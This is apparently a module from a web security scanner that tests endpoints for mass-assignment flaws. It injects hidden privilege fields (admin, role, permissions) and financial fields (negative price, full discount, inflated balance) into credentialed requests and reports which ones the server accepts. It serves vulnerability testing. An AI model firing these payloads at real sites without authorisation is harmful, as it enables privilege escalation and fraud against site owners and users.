/**
 * Reticle - Mass Assignment / Parameter Binding Testing
 * Adds extra fields to POST/PUT requests to test for unprotected model binding.
 * Attempts privilege escalation via hidden parameters.
 *
 * Severity: High (CWE-915, CVSS ~7.5-8.1) - can lead to privilege escalation
 */

const MassAssignment = (() => {
  let _running = false;
  let _aborted = false;

  // Common privilege escalation parameters to inject
  const ESCALATION_PARAMS = [
    { name: "admin", values: ["true", "1", "yes"] },
    { name: "isAdmin", values: ["true", "1"] },
    { name: "is_admin", values: ["true", "1"] },
    { name: "role", values: ["admin", "administrator", "superuser", "root"] },
    { name: "user_role", values: ["admin", "administrator"] },
    { name: "type", values: ["admin", "staff", "superuser"] },
    { name: "access_level", values: ["admin", "9999", "0"] },
    { name: "privilege", values: ["admin", "elevated"] },
    { name: "permissions", values: ["all", "*", "admin"] },
    { name: "group", values: ["admin", "administrators"] },
    { name: "group_id", values: ["1", "0"] },
    { name: "active", values: ["true", "1"] },
    { name: "verified", values: ["true", "1"] },
    { name: "approved", values: ["true", "1"] },
    { name: "status", values: ["active", "approved", "admin"] },
  ];

  // Financial/data manipulation parameters
  const MANIPULATION_PARAMS = [
    { name: "price", values: ["0", "0.01", "-1"] },
    { name: "amount", values: ["0", "-100"] },
    { name: "discount", values: ["100", "99.99"] },
    { name: "balance", values: ["999999", "0"] },
    { name: "credits", values: ["99999"] },
    { name: "quantity", values: ["-1", "0", "99999"] },
    { name: "fee", values: ["0", "-1"] },
    { name: "total", values: ["0", "0.01"] },
  ];

  /**
   * Test a form submission/API endpoint for mass assignment.
   * @param {string} url - Target endpoint
   * @param {object} originalBody - The legitimate request body (as object or string)
   * @param {object} options - { method, contentType, headers, testType: "escalation"|"manipulation"|"both" }
   */
  async function testEndpoint(url, originalBody, options = {}) {
    _running = true;
    _aborted = false;

    const method = options.method || "POST";
    const contentType = options.contentType || "application/json";
    const testType = options.testType || "both";

    const results = {
      url,
      method,
      accepted: [],
      findings: [],
      tests: [],
    };

    // Parse original body
    let bodyObj = {};
    if (typeof originalBody === "string") {
      try {
        bodyObj = JSON.parse(originalBody);
      } catch (e) {
        // URL-encoded
        const params = new URLSearchParams(originalBody);
        params.forEach((v, k) => { bodyObj[k] = v; });
      }
    } else {
      bodyObj = { ...originalBody };
    }

    // Get baseline response
    const baseline = await sendRequest(url, method, bodyObj, contentType, options.headers);
    if (!baseline || _aborted) { _running = false; return results; }

    // Select params to test
    const paramsToTest = [];
    if (testType === "escalation" || testType === "both") {
      paramsToTest.push(...ESCALATION_PARAMS);
    }
    if (testType === "manipulation" || testType === "both") {
      paramsToTest.push(...MANIPULATION_PARAMS);
    }

    for (const param of paramsToTest) {
      if (_aborted) break;

      // Skip if param already exists in original body
      if (bodyObj[param.name] !== undefined) continue;

      for (const value of param.values) {
        if (_aborted) break;

        // Add the extra parameter
        const modified = { ...bodyObj, [param.name]: value };
        const resp = await sendRequest(url, method, modified, contentType, options.headers);

        if (!resp) continue;

        const test = {
          parameter: param.name,
          value,
          status: resp.status,
          accepted: false,
        };

        // Check if the server accepted the extra parameter
        // Indicators: 200 response, no error about unknown field, different from 400/422
        if (resp.status >= 200 && resp.status < 300) {
          // Check if response differs from baseline in a meaningful way
          if (resp.body !== baseline.body || resp.status !== baseline.status) {
            test.accepted = true;
            results.accepted.push({ parameter: param.name, value, status: resp.status });
          } else if (resp.body === baseline.body) {
            // Same response might still mean it was accepted but just returned same view
            // Check if the parameter appears acknowledged in the response
            if (resp.body.includes(value) || resp.body.includes(param.name)) {
              test.accepted = true;
              results.accepted.push({ parameter: param.name, value, status: resp.status });
            }
          }
        }

        // If 422/400 with message about the specific field = it was processed (but rejected)
        if (resp.status === 422 || resp.status === 400) {
          if (resp.body.includes(param.name)) {
            test.processed = true; // Server knows about this field
          }
        }

        results.tests.push(test);
        await sleep(300);
        break; // One value per param is enough for detection
      }
    }

    // Generate findings
    if (results.accepted.length > 0) {
      const hasEscalation = results.accepted.some((a) =>
        ESCALATION_PARAMS.some((p) => p.name === a.parameter)
      );
      const hasManipulation = results.accepted.some((a) =>
        MANIPULATION_PARAMS.some((p) => p.name === a.parameter)
      );

      if (hasEscalation) {
        results.findings.push({
          severity: "high", // CWE-915
          category: "Mass Assignment (Privilege Escalation)",
          title: `Mass assignment: privilege parameters accepted`,
          description: "The endpoint accepts additional parameters that could modify user roles or permissions. An attacker may escalate privileges by injecting admin/role fields into requests.",
          url,
          evidence: `Accepted parameters:\n${results.accepted.filter((a) => ESCALATION_PARAMS.some((p) => p.name === a.parameter)).map((a) => `  ${a.parameter}=${a.value} → HTTP ${a.status}`).join("\n")}`,
          module: "mass-assignment",
        });
      }

      if (hasManipulation) {
        results.findings.push({
          severity: "high", // CWE-915
          category: "Mass Assignment (Data Manipulation)",
          title: `Mass assignment: financial/data parameters accepted`,
          description: "The endpoint accepts additional parameters that could manipulate pricing, quantities, or account balances.",
          url,
          evidence: `Accepted parameters:\n${results.accepted.filter((a) => MANIPULATION_PARAMS.some((p) => p.name === a.parameter)).map((a) => `  ${a.parameter}=${a.value} → HTTP ${a.status}`).join("\n")}`,
          module: "mass-assignment",
        });
      }
    }

    _running = false;
    return results;
  }

  async function sendRequest(url, method, body, contentType, extraHeaders) {
    try {
      const headers = new Headers();
      headers.set("Content-Type", contentType);
      (extraHeaders || []).forEach((h) => headers.set(h.name, h.value));

      const opts = {
        method,
        headers,
        credentials: "include",
        signal: AbortSignal.timeout(10000),
      };

      if (contentType.includes("json")) {
        opts.body = JSON.stringify(body);
      } else {
        const params = new URLSearchParams();
        Object.entries(body).forEach(([k, v]) => params.set(k, v));
        opts.body = params.toString();
      }

      const resp = await fetch(url, opts);
      const respBody = await resp.text();
      return { status: resp.status, body: respBody };
    } catch (e) {
      return null;
    }
  }

  function isRunning() { return _running; }
  function abort() { _aborted = true; }
  function sleep(ms) { return new Promise((r) => setTimeout(r, ms)); }

  return { testEndpoint, isRunning, abort, ESCALATION_PARAMS, MANIPULATION_PARAMS };
})();
